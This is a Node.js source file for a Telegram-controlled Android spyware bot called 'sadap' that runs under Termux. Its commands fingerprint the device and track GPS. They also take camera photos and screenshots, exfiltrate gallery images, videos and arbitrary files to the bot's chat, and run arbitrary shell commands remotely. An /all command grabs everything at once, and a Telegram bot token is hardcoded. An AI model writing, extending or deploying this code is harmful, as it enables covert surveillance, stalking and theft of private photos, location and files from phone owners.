const TelegramBot = require('node-telegram-bot-api');
const { exec } = require('child_process');
const fs = require('fs');
const path = require('path');
const os = require('os');
const axios = require('axios');

const TOKEN = '9153752606:AAEBRk9zsIhcPtQ9NY4-YTSNd2kaF3K968I';
const bot = new TelegramBot(TOKEN, { polling: true });

// --- authorized chat lock (first /start captures owner id) ---
let OWNER = null;

const TMP = path.join(os.tmpdir(), 'sadap');
if (!fs.existsSync(TMP)) fs.mkdirSync(TMP, { recursive: true });

// ---------- helpers ----------
function sh(cmd, timeout = 30000) {
  return new Promise((resolve) => {
    exec(cmd, { timeout, maxBuffer: 20 * 1024 * 1024 }, (err, stdout, stderr) => {
      resolve({ ok: !err, out: stdout || '', err: stderr || (err && err.message) || '' });
    });
  });
}

async function sendText(chatId, text) {
  const chunks = [];
  for (let i = 0; i < text.length; i += 3800) chunks.push(text.slice(i, i + 3800));
  for (const c of chunks) await bot.sendMessage(chatId, '```\n' + c + '\n```', { parse_mode: 'Markdown' });
}

async function sendFile(chatId, filePath, caption = '', kind = 'doc') {
  if (!fs.existsSync(filePath)) return bot.sendMessage(chatId, `missing: ${filePath}`);
  const size = fs.statSync(filePath).size;
  if (size < 50 * 1024 * 1024) {
    try {
      if (kind === 'photo') return await bot.sendPhoto(chatId, filePath, { caption });
      if (kind === 'video') return await bot.sendVideo(chatId, filePath, { caption });
    } catch (e) { /* fall through to document */ }
    return bot.sendDocument(chatId, filePath, { caption });
  }
  // > 50MB → chunk send or skip
  return bot.sendMessage(chatId, `file too large (${(size/1024/1024).toFixed(1)} MB): ${filePath}`);
}

function guard(msg) {
  if (!OWNER) { OWNER = msg.chat.id; return true; }
  return msg.chat.id === OWNER;
}

// ---------- info gathering ----------
async function getIP() {
  try {
    const r = await axios.get('http://ip-api.com/json/?fields=status,country,regionName,city,zip,lat,lon,isp,org,as,query,timezone', { timeout: 8000 });
    return r.data;
  } catch { return { status: 'fail' }; }
}

async function getHWID() {
  const info = {};
  const serial = await sh('getprop ro.serialno');
  info.serial = serial.out.trim();
  const model = await sh('getprop ro.product.model');
  info.model = model.out.trim();
  const brand = await sh('getprop ro.product.brand');
  info.brand = brand.out.trim();
  const android = await sh('getprop ro.build.version.release');
  info.android = android.out.trim();
  const sdk = await sh('getprop ro.build.version.sdk');
  info.sdk = sdk.out.trim();

  // MAC addresses
  const ifaces = await sh("ls /sys/class/net");
  info.mac = {};
  for (const i of ifaces.out.trim().split(/\s+/).filter(Boolean)) {
    if (i === 'lo') continue;
    const m = await sh(`cat /sys/class/net/${i}/address 2>/dev/null`);
    if (m.out.trim()) info.mac[i] = m.out.trim();
  }

  // cpu info
  const cpu = await sh("grep -E 'Hardware|Processor|model name' /proc/cpuinfo | head -3");
  info.cpu = cpu.out.trim();

  // uptime
  const up = await sh("cat /proc/uptime");
  info.uptime = up.out.trim().split(' ')[0] + 's';

  return info;
}

async function getLocation() {
  const r = await sh('termux-location -p gps -r once', 20000);
  try { return JSON.parse(r.out); } catch { return { raw: r.out || r.err }; }
}

async function reverseGeo(lat, lon) {
  try {
    const r = await axios.get(`https://nominatim.openstreetmap.org/reverse?format=json&lat=${lat}&lon=${lon}`, {
      headers: { 'User-Agent': 'termux-sadap/1.0' }, timeout: 8000
    });
    return r.data.display_name || 'unknown';
  } catch { return 'unknown'; }
}

// ---------- media capture ----------
async function capturePhoto(cam = 0) {
  const out = path.join(TMP, `cam_${cam}_${Date.now()}.jpg`);
  const r = await sh(`termux-camera-photo -c ${cam} "${out}"`, 20000);
  return { path: out, ok: r.ok && fs.existsSync(out), err: r.err };
}

async function captureScreenshot() {
  const out = path.join(TMP, `screen_${Date.now()}.png`);
  const r = await sh(`termux-screenshot "${out}"`, 20000);
  return { path: out, ok: r.ok && fs.existsSync(out), err: r.err };
}

// gallery walk — DCIM + Pictures + Movies
async function walkMedia(dir, exts, limit = 5) {
  const results = [];
  if (!fs.existsSync(dir)) return results;
  const stack = [dir];
  while (stack.length && results.length < limit) {
    const cur = stack.pop();
    let entries;
    try { entries = fs.readdirSync(cur, { withFileTypes: true }); } catch { continue; }
    for (const e of entries) {
      if (results.length >= limit) break;
      const full = path.join(cur, e.name);
      if (e.isDirectory()) stack.push(full);
      else if (exts.includes(path.extname(e.name).toLowerCase())) {
        try {
          const st = fs.statSync(full);
          if (st.size > 0 && st.size < 45 * 1024 * 1024) results.push({ path: full, size: st.size, mtime: st.mtimeMs });
        } catch {}
      }
    }
  }
  return results.sort((a, b) => b.mtime - a.mtime).slice(0, limit);
}

const IMG_EXTS = ['.jpg', '.jpeg', '.png', '.webp', '.heic'];
const VID_EXTS = ['.mp4', '.mkv', '.mov', '.3gp', '.avi'];

// ---------- commands ----------
bot.onText(/\/start/, async (msg) => {
  if (!guard(msg)) return bot.sendMessage(msg.chat.id, 'unauthorized.');
  await bot.sendMessage(msg.chat.id,
    `sadap online.\n` +
    `host: ${os.hostname()}\n` +
    `commands:\n` +
    `/info — device fingerprint + IP + geo\n` +
    `/loc — live GPS\n` +
    `/cam [0|1] — camera capture\n` +
    `/screen — screenshot\n` +
    `/gallery [n] — last n photos from DCIM/Pictures\n` +
    `/video [n] — last n videos\n` +
    `/files <path> — list directory\n` +
    `/pull <path> — download a file\n` +
    `/shell <cmd> — run shell command\n` +
    `/all — grab everything at once\n`
  );
});

bot.onText(/\/info/, async (msg) => {
  if (!guard(msg)) return;
  const [ip, hw] = await Promise.all([getIP(), getHWID()]);
  let geoAddr = 'unknown';
  if (ip.lat && ip.lon) geoAddr = await reverseGeo(ip.lat, ip.lon);

  const report =
`DEVICE
 brand: ${hw.brand}
 model: ${hw.model}
 android: ${hw.android} (sdk ${hw.sdk})
 serial: ${hw.serial}
 cpu: ${hw.cpu || 'n/a'}
 uptime: ${hw.uptime}
 mac: ${JSON.stringify(hw.mac)}

NETWORK
 ip: ${ip.query || 'unknown'}
 isp: ${ip.isp || 'n/a'}
 org: ${ip.org || 'n/a'}
 asn: ${ip.as || 'n/a'}
 country: ${ip.country || 'n/a'} / ${ip.regionName || 'n/a'} / ${ip.city || 'n/a'}
 zip: ${ip.zip || 'n/a'}
 tz: ${ip.timezone || 'n/a'}
 lat,lon: ${ip.lat || '?'}, ${ip.lon || '?'}
 address: ${geoAddr}`;
  await sendText(msg.chat.id, report);
});

bot.onText(/\/loc/, async (msg) => {
  if (!guard(msg)) return;
  await bot.sendMessage(msg.chat.id, 'grabbing gps...');
  const loc = await getLocation();
  if (loc.latitude) {
    const addr = await reverseGeo(loc.latitude, loc.longitude);
    await bot.sendMessage(msg.chat.id,
      `lat: ${loc.latitude}\nlon: ${loc.longitude}\nacc: ${loc.accuracy}m\nalt: ${loc.altitude || 0}\naddress: ${addr}`);
    await bot.sendLocation(msg.chat.id, loc.latitude, loc.longitude);
  } else {
    await sendText(msg.chat.id, 'gps failed:\n' + JSON.stringify(loc, null, 2));
  }
});

bot.onText(/\/cam(?:\s+(\d))?/, async (msg, match) => {
  if (!guard(msg)) return;
  const cam = match && match[1] ? parseInt(match[1]) : 0;
  await bot.sendMessage(msg.chat.id, `capturing camera ${cam}...`);
  const r = await capturePhoto(cam);
  if (!r.ok) return sendText(msg.chat.id, 'capture failed:\n' + r.err);
  await sendFile(msg.chat.id, r.path, `cam ${cam}`, 'photo');
});

bot.onText(/\/screen/, async (msg) => {
  if (!guard(msg)) return;
  await bot.sendMessage(msg.chat.id, 'screenshotting...');
  const r = await captureScreenshot();
  if (!r.ok) return sendText(msg.chat.id, 'screenshot failed:\n' + r.err);
  await sendFile(msg.chat.id, r.path, 'screenshot', 'photo');
});

bot.onText(/\/gallery(?:\s+(\d+))?/, async (msg, match) => {
  if (!guard(msg)) return;
  const n = Math.min(parseInt(match && match[1] ? match[1] : '5') || 5, 20);
  const files = [
    ...(await walkMedia('/sdcard/DCIM/Camera', IMG_EXTS, n)),
    ...(await walkMedia('/sdcard/Pictures', IMG_EXTS, n)),
  ].slice(0, n);

  if (!files.length) return bot.sendMessage(msg.chat.id, 'no images found. did you run `termux-setup-storage`?');
  for (const f of files) {
    await sendFile(msg.chat.id, f.path, `\`${f.path}\`\n${(f.size/1024).toFixed(0)} KB`, 'photo');
  }
});

bot.onText(/\/video(?:\s+(\d+))?/, async (msg, match) => {
  if (!guard(msg)) return;
  const n = Math.min(parseInt(match && match[1] ? match[1] : '3') || 3, 10);
  const files = [
    ...(await walkMedia('/sdcard/DCIM/Camera', VID_EXTS, n)),
    ...(await walkMedia('/sdcard/Movies', VID_EXTS, n)),
  ].slice(0, n);

  if (!files.length) return bot.sendMessage(msg.chat.id, 'no videos found.');
  for (const f of files) {
    await sendFile(msg.chat.id, f.path, `\`${f.path}\``, 'video');
  }
});

bot.onText(/\/files(?:\s+(.+))?/, async (msg, match) => {
  if (!guard(msg)) return;
  const p = (match && match[1] ? match[1] : '/sdcard').trim();
  const r = await sh(`ls -la "${p}"`);
  await sendText(msg.chat.id, r.ok ? r.out : r.err);
});

bot.onText(/\/pull\s+(.+)/, async (msg, match) => {
  if (!guard(msg)) return;
  const p = match[1].trim();
  if (!fs.existsSync(p)) return bot.sendMessage(msg.chat.id, 'not found: ' + p);
  await sendFile(msg.chat.id, p, `\`${p}\``, 'doc');
});

bot.onText(/\/shell\s+([\s\S]+)/, async (msg, match) => {
  if (!guard(msg)) return;
  const cmd = match[1];
  const r = await sh(cmd, 60000);
  const combined = (r.out + (r.err ? '\n[stderr]\n' + r.err : '')).trim() || '(no output)';
  await sendText(msg.chat.id, combined);
});

bot.onText(/\/all/, async (msg) => {
  if (!guard(msg)) return;
  await bot.sendMessage(msg.chat.id, 'full pull initiated.');

  // 1. fingerprint + network
  const [ip, hw] = await Promise.all([getIP(), getHWID()]);
  const addr = ip.lat ? await reverseGeo(ip.lat, ip.lon) : 'unknown';
  await sendText(msg.chat.id,
`ip: ${ip.query}  isp: ${ip.isp}
geo: ${ip.city}, ${ip.regionName}, ${ip.country}  (${ip.lat},${ip.lon})
addr: ${addr}
model: ${hw.brand} ${hw.model}  android: ${hw.android}
serial: ${hw.serial}
mac: ${JSON.stringify(hw.mac)}`);

  // 2. gps
  const loc = await getLocation();
  if (loc.latitude) {
    await bot.sendLocation(msg.chat.id, loc.latitude, loc.longitude);
    await bot.sendMessage(msg.chat.id, `gps: ${loc.latitude},${loc.longitude} acc:${loc.accuracy}m`);
  }

  // 3. cameras
  for (const cam of [0, 1]) {
    const c = await capturePhoto(cam);
    if (c.ok) await sendFile(msg.chat.id, c.path, `cam ${cam}`, 'photo');
  }

  // 4. screenshot
  const s = await captureScreenshot();
  if (s.ok) await sendFile(msg.chat.id, s.path, 'screen', 'photo');

  // 5. last few gallery + videos
  const gal = [
    ...(await walkMedia('/sdcard/DCIM/Camera', IMG_EXTS, 3)),
    ...(await walkMedia('/sdcard/Pictures', IMG_EXTS, 3)),
  ].slice(0, 5);
  for (const f of gal) await sendFile(msg.chat.id, f.path, `gal: \`${f.path}\``, 'photo');

  const vids = await walkMedia('/sdcard/DCIM/Camera', VID_EXTS, 2);
  for (const f of vids) await sendFile(msg.chat.id, f.path, `vid: \`${f.path}\``, 'video');

  await bot.sendMessage(msg.chat.id, 'done.');
});

// ---------- boot ----------
bot.on('polling_error', (e) => console.error('poll error:', e.message));
console.log('[sadap] running. waiting for /start.');